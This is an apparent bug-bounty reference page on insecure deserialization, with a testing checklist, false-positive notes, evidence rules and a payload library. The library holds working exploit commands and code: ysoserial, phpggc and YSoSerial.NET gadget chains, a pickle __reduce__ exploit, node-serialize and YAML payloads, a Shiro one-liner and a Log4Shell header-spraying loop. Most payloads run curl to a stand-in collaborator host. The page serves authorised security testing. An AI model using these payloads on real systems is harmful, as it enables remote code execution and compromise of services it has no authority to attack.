# Insecure Deserialization — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus (`hunt-deserialization/SKILL.md`, 22 disclosed reports)
> + writeups corpus. Reference material only — NOT a confirmed finding. Promote any specific
> instance through the normal Exploitability Gate (AGENTS.md §10) before reporting.

## Attacker Model

Deserialization bugs are almost always **Critical** — they lead directly to RCE with no
prerequisite conditions beyond "attacker-controlled bytes reach a deserializer." Unlike most
RCE classes, there is rarely a partial/low-severity version: either the gadget chain executes
or it doesn't.

## Testing Checklist

1. Fingerprint the serialization format in any opaque base64/binary param, cookie, or body field
   before guessing the language:
   - Java: starts `AC ED 00 05` (hex) / `rO0A` (base64 prefix)
   - PHP: `O:8:"stdClass":0:{}` pattern (`unserialize()` input)
   - Python pickle: starts `\x80\x04` (protocol 4) or `\x80\x02`
   - .NET: `__VIEWSTATE` field present; check whether `__VIEWSTATEENCRYPTED=""` (signed but
     unencrypted — the dangerous combination)
   - Ruby: `Marshal.load` / `Marshal.restore` in visible source or stack traces
2. Check header/cookie signals: `Content-Type: application/x-java-serialized-object`, a cookie
   with an `rO0=`-prefixed value, `Cookie: rememberMe=` (Apache Shiro — default AES key is a
   known, directly-exploitable misconfig), endpoints under `/remoting/`, `/invoker/`,
   `/jmx-console/`, `/wls-wsat/`.
3. For every user-controlled field reaching a template/header/log sink, test JNDI/Log4Shell
   interpolation: `${jndi:dns://<collab-host>/<marker>}` in `User-Agent`, `X-Forwarded-For`,
   `Referer`, and any JSON body field — fire one unique marker per header so a DNS hit is
   attributable.
4. Grep source (if available) for raw deserialization calls: `unserialize(` (PHP),
   `pickle.loads(` (Python), `Marshal.load`/`Marshal.restore` (Ruby), `yaml.load(`/`YAML.load`
   without a safe loader (Python/Ruby), `new Yaml()`/`SnakeYAML` without type restriction (Java).
5. For PHP targets with NO visible `unserialize()` call: any filesystem function
   (`file_exists`, `fopen`, `getimagesize`) invoked on a `phar://` path still deserializes PHAR
   archive metadata — zero `unserialize()` needed if there's a file-upload + any fs-touching
   sink on the uploaded path.
6. Always set up an OOB listener (interactsh/Collaborator) before firing any gadget chain —
   many gadget chains are blind (no reflected output) and only confirm via a DNS/HTTP callback.

## Technique / Payload Library

### Java — ysoserial gadget chains
```bash
java -jar ysoserial-all.jar CommonsCollections6 \
  'curl http://COLLAB_HOST/ysoserial' | base64 -w0
# send as body / cookie to the suspected deserialization endpoint
```
Apache Shiro `rememberMe` cookie: default AES key is public — `shiro_exploit.py -u <target> -c "id"`
achieves direct RCE with no gadget-chain guessing required.

### PHP — object injection (phpggc)
```bash
git clone https://github.com/ambionics/phpggc
php phpggc -l                          # list available gadget chains
php phpggc Laravel/RCE5 system id | base64
```
Also test the phar:// no-`unserialize()`-needed path:
```bash
phpggc -p phar -o poly.jpg Monolog/RCE1 system id   # valid-image + phar polyglot
# reach via any fs call: phar://uploads/poly.jpg/x
```

### Python — pickle
```python
import pickle, os, base64
class Exploit(object):
    def __reduce__(self):
        return (os.system, ('curl http://COLLAB_HOST/pickle-rce',))
print(base64.b64encode(pickle.dumps(Exploit())).decode())
```
Also: `yaml.load()` pre-5.1 default-unsafe (CVE-2017-18342) —
`!!python/object/apply:os.system ['curl http://$COLLAB/yaml']`.

### .NET — ViewState
```bash
# Check for __VIEWSTATE present without __VIEWSTATEMAC / with __VIEWSTATEENCRYPTED=""
dotnet YSoSerial.exe -f BinaryFormatter -g TypeConfuseDelegate \
  -c "cmd /c curl http://COLLAB_HOST/viewstate-rce" -o base64
```
Needs the `<machineKey>` validationKey — recoverable via `web.config` leak, subdomain takeover
of a sibling app sharing the key, or (historically) the CVE-2025-53770/53771 ToolShell chain.

### Ruby — Marshal
```bash
grep -r "Marshal.load\|Marshal.restore" --include="*.rb" .
# Gem::Requirement / Gem::Installer gadgets via ruby-advisory-db
```

### Node.js — `node-serialize` IIFE (CVE-2017-5941)
```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://$COLLAB/node')}()"}
```

### Log4Shell / JNDI (format-agnostic — test on every target, not just known-Java stacks)
```bash
for HEADER in "User-Agent" "X-Forwarded-For" "Referer" "X-Api-Version" "Accept-Language"; do
  curl -s https://$TARGET/ -H "$HEADER: \${jndi:dns://$COLLAB_HOST/$HEADER}" &
done
```

## Known False-Positive Patterns

- A gadget chain that errors differently than a benign value is a **lead**, not confirmation —
  the error may come from strict type-checking before deserialization, not from gadget
  execution. Require either an OOB callback or an observable server-side effect (file write,
  command output) before promoting.
- `__VIEWSTATE` present alone is not a finding — confirm `__VIEWSTATEENCRYPTED=""` (signed but
  unencrypted) AND that you can recover/derive the `<machineKey>`; otherwise the forge step
  cannot succeed and the "vulnerability" is unexploitable in practice.
- A `rememberMe` cookie present does not by itself mean Shiro is using the default key — confirm
  the known-key gadget actually decrypts/executes before claiming RCE.

## Evidence Requirements

- OS command output (`id`/`whoami`/`hostname`) returned in-band, OR a confirmed DNS/HTTP OOB
  callback from the gadget chain with the server's source IP.
- The exact gadget chain name/tool version used (ysoserial gadget, phpggc chain id, etc.) so
  triage can reproduce without guessing.
- For ViewState: the recovered/derived `machineKey` value is sensitive — note its exposure path
  in the report but do not paste the raw key into evidence files per AGENTS.md §8 hygiene rule.

## Related Writeups

- `remote-code-execution-java-deserialization-in-manager.paypal.com` — real-world Java
  deserialization RCE on a payments platform admin console.
- `remote-code-execution-java-deserialization` — general Java deserialization writeup, useful
  for gadget-chain selection methodology.

## Sources

- `skills2/hunt-deserialization/SKILL.md` (22 disclosed reports)
- `skills2/Rce/Rce.md` (deserialization → RCE cross-references)
- `skills2/hunt-rce/SKILL.md` Chain 5 (ViewState/ToolShell) and Chain 4 (prototype pollution,
  adjacent class)
- writeups/index.md grep: `remote-code-execution*deserialization*`
